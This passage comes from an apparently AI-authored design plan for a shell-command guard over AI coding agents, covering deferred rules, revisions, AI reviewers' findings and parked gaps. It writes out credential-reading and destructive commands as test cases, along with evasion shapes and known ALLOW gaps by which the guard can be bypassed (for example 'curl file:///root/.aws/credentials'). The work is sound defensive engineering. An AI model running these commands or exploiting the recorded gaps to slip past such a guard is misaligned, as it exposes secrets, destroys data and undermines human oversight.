  right answer for a product that targets adversaries. AMH's guard targets mistakes (second
  design rule), and its constitution binds what no script sees.
- **Reading shell scripts from disk before they run.** Their RR-5 reads `bash setup.sh` on a best
  effort. **DB-027** decides that a guard never opens a file.
- **Expanding literal variables, `for` lists and `cd` operands.** These are their RR-6 tracking
  of `c=rm; "$c" -rf dir` and the like. They are evasion shapes under the second design rule.
  Reopen on an incident. The command-guard gap plan proposes the literal `cd` alone as its G9b, a draft.
- **Scanning inline interpreter code for dangerous commands** (`interpreter.dangerous-command`).
  **DC-007** declined a broader interpreter advisory. **DD-019** is AMH's narrow version.
- **Refusing `rm -rf` outside the working directory, or of the working directory itself**
  (`rm.recursive-force-outside-cwd`, `rm.recursive-force-cwd-self`).
  - `AGENTS.md` requires destructive tests to run in a `mktemp -d`, which is outside the working
    directory by construction. So that rule would refuse the practice the constitution mandates.
  - The one-time advisory already stops such a deletion once: `rm -rf ../outside` is ADV.
  - The boundary itself belongs to the research-gaps plan. Its H4a, since built, specifies it
    as containment rather than as a command-text rule, with temporary directories, caches and git
    worktrees as legitimate access outside the tree.
- **Allowing `--force-with-lease`.** An `AGENTS.md` hard boundary says never force-push.
- **Treating the coding CLIs' config files as secrets.** These are `.claude/settings.json`,
  `~/.claude.json`, `.mcp.json`, `~/.codex/config.toml` and the rest.
  - The ladder reads `.claude/settings.json` through `scripts/guards/adapter-set.sh`, and agents
    edit the adapters as ordinary units, so refusing reads or edits would block both.
  - The narrow self-protection AMH needs exists already: `Edit(//**/.git/hooks/**)` (**DD-051**)
    and the adapter pins. The command-guard gap plan proposes to add the guard script itself (G10a, a draft).
  - `~/.claude.json` and `.mcp.json` can hold MCP server tokens. They stay deferred under N4a's
    rule on mixed config files.
- **`git -c alias.x='!…'` and a `GIT_SSH_COMMAND` override.** Both are constructed shapes
  (second design rule).
- **`unshare` user namespaces** (`unshare.user-namespace`). Escaping a sandbox is containment's
  problem. The guard's machine-mode note says a container or VM is containment, and the
  research-gaps plan's H4a covers the host sandbox.
- **cc-safety-net's ambiguous `git checkout <ref> <path>` rule** (`git.checkout-ambiguous`), and
  its other literal-target git denials. These are the false positives the `operands_unknown_target`
  comment declines.
- **`git clean -f` without `-d`.**
  - It removes untracked files but not untracked directories, and AMH's verb list says
    `git clean -f -d`.
  - Deferred, pending the verb list's provenance and a separate scope decision. No rationale is
    inferred from the `rm` rail; no row stating one was found.
- **Blocking every upload to a remote host** (`network.upload-remote`). cc-safety-net's own
  default, Standard, does not enable it, because it refuses ordinary uploads. N3 takes only the
  slice that names a listed secret.
- **The product surface:**
  - the GUI;
  - installers for sixteen CLIs;
  - `npx` distribution;
  - JSON rulebook packs;
  - the library API;
  - localisation;
  - sharing team policy through `.cc-safety-net/`.

  AMH ships scripts and adapters in each repository. Machine mode (**DD-063**) is its user-level
  counterpart.
- **An audit log of every decision, and replaying it.**
  - The research-gaps plan's H7 records that hook markers and run receipts were refused
    (**DA-024**, **DA-025**). A log of the guard's decisions is the same kind of record.
    Reopening it is the owner's call (§2, decision 2).
  - Command text can hold a literal credential. Comments in `scripts/command-guard.sh` note that
    its advisory state file is world-readable, sits at a predictable path and outlives the
    session. That is why the interpreter tier's rearm key is a digest; a self-test keeps it
    opaque.
  - A log of command text would be a second credential store.
  - Any cost figure for N10 needs a corpus for the same reason. A corpus has to come from somewhere
    other than logging live sessions, unless the owner decides otherwise.
- **Its LLM evals (`evals/`).** They test its own `/cc-safety-net` skill explaining a block, not
  how an agent behaves after a refusal. Nothing there carries over. How an agent behaves after a
  refused deletion is the research-gaps plan's H7, replicated across models by its H6a.
- **Its residual-risk JSON registry, adjudicated by an independent classifier.** The ledger and
  the guard header's index already hold that record. A classifier's agreement consumed as a
  gate's input is the **D-014** shape that an `AGENTS.md` hard boundary forbids.
- **`doctor`-style verification that the hook is installed.**
  - **DA-024** refused a `runtime-doctor.sh`, and **DA-022** refused hook-invocation detection,
    because observing a hook fire needs one vendor's signals.
  - `scripts/guards/adapter-set.sh` and the session banner already cover what can be checked.
  - The research-gaps plan's lesson 4 says the rest: a check of the configuration is not a check
    of the runtime.

## 6. Not verified

- cc-safety-net's behaviour. Its verdicts were read from its source and its committed table, and
  its code was not run.
- Whether any §3.4 store exists on a user's machine. N4a checked the paths against vendor sources, ran no tool, and found
  no file for the Antigravity CLI's session login.
- Whether Google's recursive metadata listing includes the token on an ordinary VM. N6a checked the §3.5 hosts and
  N6b's paths against vendor sources, and none it read settles this one.
- Whether any metadata endpoint is reachable from this cloud session. Checking would mean making
  the very fetch N6b would refuse.
- Public incidents for any §3.6 shape. None was searched for.
- How Codex's hook payload presents a command, and whether it arrives wrapped in `bash -lc`. Not
  checked; it bears on how much N7b is worth for the Codex adapter.
- Every unit's behaviour on Windows, and through the PowerShell arm.
- Any §3 outcome by an independent party. The reviewer could not replay them (§3).
- N7a's reading of zsh and ksh options: neither shell was installed.
- Whether checkout and restore or reset agree beyond §3's one scenario.
- How often a host wraps commands in `bash -c`, and N7b's runtime cost.
- cc-safety-net's rulebook-pack implementations, GUI and installers, and its complete verdict table,
  which N1 did not review (§4.1).

## 7. Revisions

- **Rev 1 (2026-11-09):** drafted and committed (N0) on the owner's ask, after the chat comparison.
  It corrects that report's `git switch --discard-changes` claim (§3.2).
- **Rev 1, amended (2026-11-09):** on the owner's ask, cross-checked against the
  harness-research-gaps plan so that neither plan duplicates the other. The amendment:
  - adds §1.1, which lists what that plan owns;
  - moves N6 to deferred, behind H4a, since a network allowlist contains that fetch where a sandbox
    runs and N6 has no AMH incident;
  - adds one line each to N3 and N7 saying neither is containment;
  - points four §5 entries at that plan or at **DA-022**, **DA-024** and **DA-025**: deleting
    outside the tree, the evals, the audit log and `doctor`. The evals entry now names H7, not
    H6a.

  It also adds that plan to N1's reading and its questions, and puts it outside N1's mandate.
  No measurement changed.
- **Rev 2 (2026-11-09):** N1's review folded (§8). It rewrites N2, N3, N4, N5 and N10, splits N6 into
  N6a and N6b and N7 into N7a and N7b, reorders the units, and corrects §3's replay script, its
  shape count and its git claim.
- **Rev 3 (2026-12-25):** G1's review folded (§8.1). It splits N4 into N4a and N4b, promotes N6b and, from N9,
  N9a and N9b, rewrites N3, N5, N7a and N7b in part, gives every code unit an acceptance, and reorders the units.
- **Rev 2, amended (2026-12-25):** adopted and made ready for the plan runner: §2, items 1 and 3 to 9,
  the Status block, G1 as this plan's next unit, and §9. No unit's scope changed.
- **Rev 3, amended (2026-12-25):** N2 done; it added N2a before N5 and four findings (§9).
- **Rev 3, amended (2026-12-25):** N6a done; it added no unit and no finding, and a paragraph to N6b's scope.
- **Rev 3, amended (2026-12-25):** N4a done; it added no unit and no finding, and a pointer to its table in N4b's scope.
- **Rev 3, amended (2026-12-25):** N3 done; it added no unit and two findings, one parked and one moved (§9).
- **Rev 3, amended (2026-12-25):** N6b done; it added no unit and no finding, settled its scope's open points, and left N3-F1 parked.
- **Rev 3, amended (2026-12-25):** N4b done; it added no unit and no finding, and settled what the table's part 3 left to it.
- **Rev 3, amended (2026-12-25):** N2a done; it added no unit and one finding, parked (§9).
- **Rev 3, amended (2026-12-25):** N5 done; it added no unit and no finding, and notes under its scope what it settled.
- **Rev 3, amended (2026-12-25):** N9a done; it added no unit and no finding, and notes under its scope what it settled.
- **Rev 3, amended (2026-12-25):** N9b done; it added no unit and one finding, moved (§9), and notes under its scope what it settled.
- **Rev 3, amended (2026-12-25):** N7a done; it added no unit and no finding, notes under its scope what it settled, and gives N7b what it found.

## 8. Review of rev 1 and how rev 2 answers it

The reviewer was gpt-6-astra at `-e high` (§4.1, N1). "Replayed" means the implementing session ran
it at `b31e589`. "Read" means that session read the cited source and found what the finding says.
None of this was replayed by the reviewer, whose sandbox could not.

| Finding | Re-checked | Outcome in rev 2 |
|---|---|---|
| F1 (P1): the replay script hides infrastructure failure, and two refusals are not proof of DENY | The reviewer's `mktemp` failure is its report. Read: advisory classes run in sequence. Replayed: the corrected script changes no verdict | Rewrite: §3's script and method; outcomes labelled as unreplayed by the reviewer |
| F2 (P2): the 99 is unreconciled; N2's buckets are incomplete | Replayed: 79 + 7 = 86 extracted. 99 not reproducible | Rewrite: §3 states the gap; N2 partitions every row, cross-tabs, and times a subset |
| F3 (P1): N3 judges every operand, against the `cp` arm's reasoning and its own text | Read: the arm excludes destinations; rev 1's text excluded remote operands while claiming them. Replayed: `scp -i id_rsa …` is ALLOW | Rewrite: source roles per tool; new controls; no new incident needed |
| F4 (P2): N3's curl grammar is too coarse | Read: upstream's `--data-urlencode` handling. Replayed: `.pem` and `.key` are ADV | Rewrite: per-option extraction, literal controls, tiers preserved, after S1 |
| F5 (P1): N4's precision evidence is unspecified | Read: **DD-052** lists more stores than its incident's three; **DB-027**'s "a guard never opens a file" | Rewrite: vendor-source table; mixed config files stay deferred; no incident per member |
| F6 (P2): N5 misses multi-operand path checkout; "exactly" is unproven | Read: both gates. Replayed: `git checkout HEAD .` is ALLOW and discards; each pair matched in one index-and-worktree scenario, so "exactly" is removed as a generalisation | Rewrite: N5's scope and option parsing; §3's experiment widened |
| F7 (P1): `SPLIT_WORDS` is not shell source | Read: both quote-deleting sites. Replayed: the inner program is ALLOW and its quote-stripped form is DENY | Rewrite: N7 split; N7a decodes one quoting layer |
| F8 (P1): N7's evidence and recursion are underspecified | Read: the header's wrapper sentence, **DD-062**, and the resets on entry to `check_command_reading`. Host wrapping frequency unverified | Rewrite: N7b keeps the unit, marks the depth limit as new policy, isolates state, keys advisories per inner identity. Answers "mistake or evasion": mistake-bearing |
| F9 (P1): N6's deferral rests on the wrong reason | Read: research-gaps H4a's outside-the-boundary list. Vendor semantics unverified | Overturn: N6a promoted after N2; N6b deferred on verified endpoints and an accepted justification; the other-path advisory deleted |
| F10 (P2): N8 overstated what N1 could do and its false-positive claim | Read: **DD-018**. Replayed: `find ~ -name '*.log' -delete` is ALLOW | Owner queue: N8. N8 and §5's `git clean` text corrected; N9 stays deferred |
| F11 (P2): N10 conflates presence refusal with interpretation | Read: `docs/residual-risk.md` upstream, at lines 96 to 107 rather than the 96 the finding cites | Rewrite: both designs deferred; the 0.01% threshold not adopted |
| F12 (P2): rev 1 missed backup-name variants and positional-shell handling | Read: both upstream sources. Replayed: `id_rsa.bak` is ALLOW and `.env.bak` is DENY | Add: an N2 category and inventory; implementation deferred |
| F13 (P3): §5's exclusions stand | No change requested. **DC-007**, **DA-024** and **DA-025** were located; their reasoning was not re-read | Keep; no further reviewer owed for N1 |
| F14 (P2): the order, and interleaving with the other plans | Read: the spill-guard order and the research-gaps order | Owner queue: §2, decision 3. The N order is applied in §4 |

**N1's verdict:** "REWRITE rev2 before adoption; approve no execution. Certainty: HIGH for source
contradictions, MODERATE overall."

### 8.1 G1's review of rev 2 and how rev 3 answers it

The reviewer was Gemini 4 Neon at `-e high` (§4.1, G1). Its ids run over both plans; the rows on the gap plan are
in that plan's §9. "Replayed" and "measured" are this session's, at `28fef29`; "read" means it opened the cited
code. Neon inferred 30 verdicts from the code: 26 replayed as it said and 4 did not, all four in the gap plan's rows.

| Finding | Re-checked | Outcome in rev 3 |
|---|---|---|
| R1 (P2): N9 row by row | Measured: `git reflog expire --all` alone keeps every entry, so it is no trigger. Read: **DD-018** and **DD-106** hold the permanent list | Add N9a and N9b. **In part:** advisory tier only; a literal ordinary `rsync` destination stays silent; the permanent tier goes to the owner |
| R2 (P2): promote N6b | Read: **DD-074** removed its bar | Overturn: N6b is in §4.1, after N3, on N6a's verified paths only |
| R5 (P2): pointers to finished plans | Read: both are archived; **DD-193** and **DD-194** hold S6b and S6c | Rewrite: §1.1, N3, N7b |
| R7 (P2): four adapters, not two | Read: `ADAPTER_FILES` in `amh.conf` | Rewrite: N4a's first group |
| R8 (P2): N7b's note on resets and cost is out of date | Read: `check_command` runs up to four readings; the reset list is longer | Rewrite: N7b |
| R9 (P3): five advisory classes, not six | Read: `check_command_reading` calls five | Rewrite: §3; eight attempts stay |
| R10 (P3): split N2's replay | Measured: 50 to 120 ms a shape | Rewrite: N2 |
| R11 (P1): N3, N4, N5 and N7b had no acceptance | Read: so | Add: §4's common acceptance |
| R12 (P2): N3's grammar and fixtures | Replayed: today's verdicts of the new controls | Rewrite: N3 |
| R13 (P1): N4 is two units | Read: N4's text. Its line reference for the adapter guard names another check | Split: N4a, N4b |
| R14 (P1): N5 and `switch`, `--pathspec-from-file`, `"$f"` | Measured in scratch repositories: `git switch -f` changes nothing; `--pathspec-from-file` discards under both verbs; `git checkout -p .` with no terminal does not | Rewrite: N5, with the `-p` control and the `./` note added by the session |
| R15 (P2): N7a and `bash_words` | Read: the `$` stays in the word | Rewrite: N7a |
| R16 (P1): N7b's advisory key and its depth bound | Read: each tier's key | Rewrite: N7b; the bound is a fork for Carbon |
| R30 (P2): links between the two plans | Read: both plans | Add: §1.1, §5, and N4a's last three candidates |
| R38 (P2): the order | Follows from the rows above | Reorder: §4 |

**Neon's verdict:** "Both plans require material revision before execution"; certainty HIGH for its reading of the
code, and the replayed verdicts only once run.

## 9. Findings

What the units find outside their scope, placed by §2, item 9. Eight: four from N2, whose report has the measurements, two
from N3, one from N2a and one from N9b.

- **N2-F1 — a git option with a separate value hides the verb.** Moved to the command-guard gap plan's §8 as F9.
- **N2-F2 — a literal `-C` hides "no operand" from the unknown-target gate.** Became unit N2a (§4.1).
  It is none of the four fork kinds: the change is reversible, the gate's own comment is the spec, the
  version would be a PATCH, and no process changes.
- **N2-F3 — a credential directory read or archived whole, parked.** `tar czf out.tgz ~/.ssh`, `cp -r ~/.ssh /tmp/x`,
  `grep -r x ~/.aws`, and an archiver on a listed file (`tar czf out.tgz ~/.ssh/id_rsa`) are ALLOW. The rail lists
  files, for **DD-052**'s precision, and a directory rule would refuse ordinary work that nobody has measured. It
  reopens when a session reads or archives such a directory or file this way. An archiver would go beside `cp`, whose
  destination is not judged, and not in the reader list. Two checks, since one half can close alone:
  `scripts/command-guard.sh --command 'tar czf out.tgz ~/.ssh'` and the same with `~/.ssh/id_rsa` — exit 0 means open.
  It is none of the four fork kinds: nothing is built, and a later unit would bring its own choice.
- **N2-F4 — backup names of a credential file, parked.** `cat id_rsa.bak` is ALLOW, as the guard's header says, and
  `cat .env.bak` is DENY. The table holds such names only as bare strings, so it is no evidence of use. An exact list
  of eight endings matched none of 16 benign names. It reopens when a session is seen reading or printing such a
  copy, or when the endings are measured against the file names of real repositories. It is none of the four fork kinds:
  nothing is built. Check: `scripts/command-guard.sh --command 'cat id_rsa.bak'` — exit 0 means open.
- **N3-F1 — `curl` reads a listed file through a `file://` URL, parked.** `curl file:///root/.aws/credentials` prints the
  file and is ALLOW, before N3 and after it. It is a read, not a file sent off the machine, so it is outside N3's scope; the
  guard's header names it. It reopens when a session is seen reading a listed file that way, or when a unit reads
  curl's URL operands for another reason, as N6b does, and can judge this one at no extra cost. N6b tried it
  and took it out (2026-12-25): its review showed a widening of its own, whose refusal can show a token that stood in the
  address. So only the first condition still stands. It is none of the four
  fork kinds: nothing is built. Check: `scripts/command-guard.sh --command 'curl file:///root/.aws/credentials'` — exit 0
  means open.
- **N3-F2 — a key or `.env` behind a backslashed Windows path.** Moved to the command-guard gap plan's §8 as F10.
- **N9b-F1 — `git prune` deletes what `git gc --prune=now` does, and passes.** Moved to the command-guard gap plan's §8 as F11,
  where the owner asked on 2026-12-25 for open findings about the guard to go.
- **N2a-F1 — an advisory's record does not say which git option a directory came from, parked.** The record holds a command's
  operands sorted, git's directory values among them, so rerunning one spelling clears another aimed at a different tree:
  `git -C x reset --hard` clears `git --git-dir=x reset --hard`, which discards the current directory's tree, and
  `git -C x -C y …` clears `git -C y -C x …`. `git -C "$X" reset --hard` cleared `git reset --hard "$X"` before N2a too. It
  reopens when a session is seen running two such spellings on one name, or when a unit changes that record for
  another reason. It is none of the four fork kinds: nothing is built. Check, in a scratch directory `d`, each command run once:
  `DESTRUCTIVE_ADVISORY_STATE=d/s scripts/command-guard.sh --command 'git -C x reset --hard'`, then the same with
  `git --git-dir=x reset --hard` — exit 0 from the second means open.
